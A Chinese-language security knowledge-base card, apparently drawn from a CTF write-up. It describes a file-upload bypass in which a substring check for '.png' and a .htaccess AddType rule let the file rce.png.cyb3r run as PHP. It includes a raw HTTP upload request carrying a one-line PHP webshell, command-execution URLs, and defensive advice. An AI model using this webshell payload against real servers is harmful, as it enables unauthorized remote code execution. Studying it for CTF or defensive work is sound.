---
id: web-generic-file-upload-filename-contains-image-ext-htaccess-addtype-getshell
title: 上传只校验文件名「包含」图片后缀 + 目录 .htaccess AddType 自定义扩展名：rce.png.cyb3r 被解析为 PHP getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: filename-contains-image-ext-htaccess-addtype-custom-ext
tags:
- web
- file-upload
- htaccess
- addtype
- apache
- php
- webshell
- bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:45:18+08:00'
  notes: 已对照原文与截图核对：dummy.txt 被拒并提示 There is no .png/ .jpg/ .gif in that file name；dummy.png.txt 通过；/uploads/Don't open/ 下存在 .htaccess（Options +Indexes 与 AddType application/x-httpd-php .cyb3r）；rce.png.cyb3r 上传成功，?cmd=pwd 回显 /var/www/html/uploads，ls 找到 flag 目录；phpbash 改名 shell.png.cyb3r 亦可。未实机复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-filename-contains-image-ext-htaccess-addtype-getshell/
draft: false
kb_aliases:
- 文件名包含 png 即可上传
- 子串校验图片后缀绕过
- AddType 自定义扩展名 解析
- .cyb3r 解析 PHP
- 任意位置带 .png 的文件名
- 末尾 php 被剥离 上传绕过
---

## 一句话结论

上传点只检查“文件名里是否出现 `.png`/`.jpg`/`.gif`”（子串匹配，任意位置；末尾的 `.php` 会被去掉），而上传目录下的 `Don't open/` 子目录里有一份 `.htaccess` 写着 `AddType application/x-httpd-php .cyb3r`。于是把一句话命名为 `rce.png.cyb3r` 上传：文件名含 `.png` 通过校验，落到磁盘后扩展名 `.cyb3r` 又被 Apache 交给 PHP 解析，访问 `?cmd=whoami` 即得 www-data。

## 原理

- **校验缺陷**：服务端判断“有没有图片后缀”用的是子串包含（如 `if '.png' not in name ...`），不是取真正的扩展名比对白名单——文件名任意位置带 `.png` 即可通过；还额外把末尾 `.php` 剥掉，防的是常规 `xxx.php` 直接落地。
- **自定义扩展名解析**：`/uploads/Don't open/.htaccess` 内容为 `Options +Indexes` 与 `AddType application/x-httpd-php .cyb3r`——Apache 的 mod_mime 把所有 `.cyb3r` 结尾文件交给 PHP 处理器。`Options +Indexes` 同时让上传目录可列目录，`.htaccess` 得以下载/查看。
- **组合**：`rce.png.cyb3r` → 名字里有 `.png`（过校验）→ 真实扩展名 `.cyb3r`（被 `.htaccess` 映射成 PHP）→ 内容 `<?php system($_GET['cmd']); ?>` 执行。
- 上传目录可列目录暴露了目录结构（`Don't open/`、`.htaccess`、其他上传文件），是找解析扩展名/口令的关键线索。

## 触发条件

- 上传接口只用“文件名包含图片后缀”这类子串校验，或直接取末尾之外的后缀；
- Apache 上传目录启用了 `.htaccess`（AllowOverride 允许），且已有/可写 `AddType`/`SetHandler` 把某自定义扩展名映射到 PHP；
- 上传目录 `Options +Indexes` 可列目录；
- 可把 PHP 代码写进上传文件内容。

## 利用步骤

1. 上传 `dummy.txt` → 被拒，提示 “There is no .png/ .jpg/ .gif in that file name”。
2. 改名 `dummy.png.txt` 再传 → 通过，回显 `Image uploaded to: uploads/dummy.png.txt`。
3. 访问 `/uploads/` 目录索引 → 发现 `Don't open/` 子目录 → 打开得 `.htaccess`：`Options +Indexes` + `AddType application/x-httpd-php .cyb3r`。
4. 上传 `rce.png.cyb3r`（内容 `<?php system($_GET['cmd']); ?>`）→ 上传成功。
5. 访问 `/uploads/rce.png.cyb3r?cmd=whoami` → `www-data`；`?cmd=pwd` → `/var/www/html/uploads`；`?cmd=ls` 找到 flag 目录（如 `7H3-FL4G-1S-H3r3`）→ `?cmd=ls 7H3-FL4G-1S-H3r3` 读 flag。
6. 也可传一个交互式 shell（phpbash 等）改名 `shell.png.cyb3r` 获得终端，逐条执行。

## PoC

```http
POST / HTTP/1.1
Host: target:8079
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="rce.png.cyb3r"
Content-Type: application/octet-stream

<?php system($_GET['cmd']); ?>
------x--
```

```text
GET /uploads/rce.png.cyb3r?cmd=whoami   ->  www-data
GET /uploads/rce.png.cyb3r?cmd=ls       ->  找到 FLAG 目录名
GET /uploads/rce.png.cyb3r?cmd=ls%20<FLAG目录>
```

```text
# /uploads/Don't open/.htaccess
Options +Indexes
AddType application/x-httpd-php .cyb3r
```

## 变体与关联

- [[web-generic-file-upload-htaccess-handler-override]]（自己上传 .htaccess 用 SetHandler/AddType 让图片后缀被 PHP 解析）
- [[web-generic-crlf-htaccess-addtype-png-image-webshell]]（CRLF 注入 .htaccess 追加 AddType）
- [[web-generic-file-upload-htaccess-auto-append-php-filter-base64]]、[[web-generic-file-upload-ai-first-1kb-scan-padding-htaccess-webshell]]
- [[web-generic-file-upload-apache-multi-extension-php-png-uppercase-delete-bypass]]（多后缀解析 + 大小写绕过删除）
- [[ctf-web-extract-server-remote-addr-upload-dir-traversal-htaccess-escape]]（另一道 CTF 上传题里的 .htaccess/上传目录玩法）
- 边界：本卡前提是服务端已存在把自定义扩展名映射到 PHP 的 `.htaccess`（或可写 .htaccess）；若 `.htaccess` 不生效（AllowOverride None）则需换用多后缀/解析漏洞路线。

## 检测与防御

- 上传校验应取真正的最后扩展名做白名单比对（`pathinfo`），不要用子串包含；不要只剥 `.php`。
- Apache 上传目录设 `AllowOverride None` 并禁用 `Options Indexes`；PHP 只解析 `.php`。
- 审计：上传目录出现 `.htaccess`/`AddType`/`SetHandler` 与非常规扩展名可执行文件即告警；定期清查用户上传目录中的 `.htaccess` 与自定义扩展名文件。
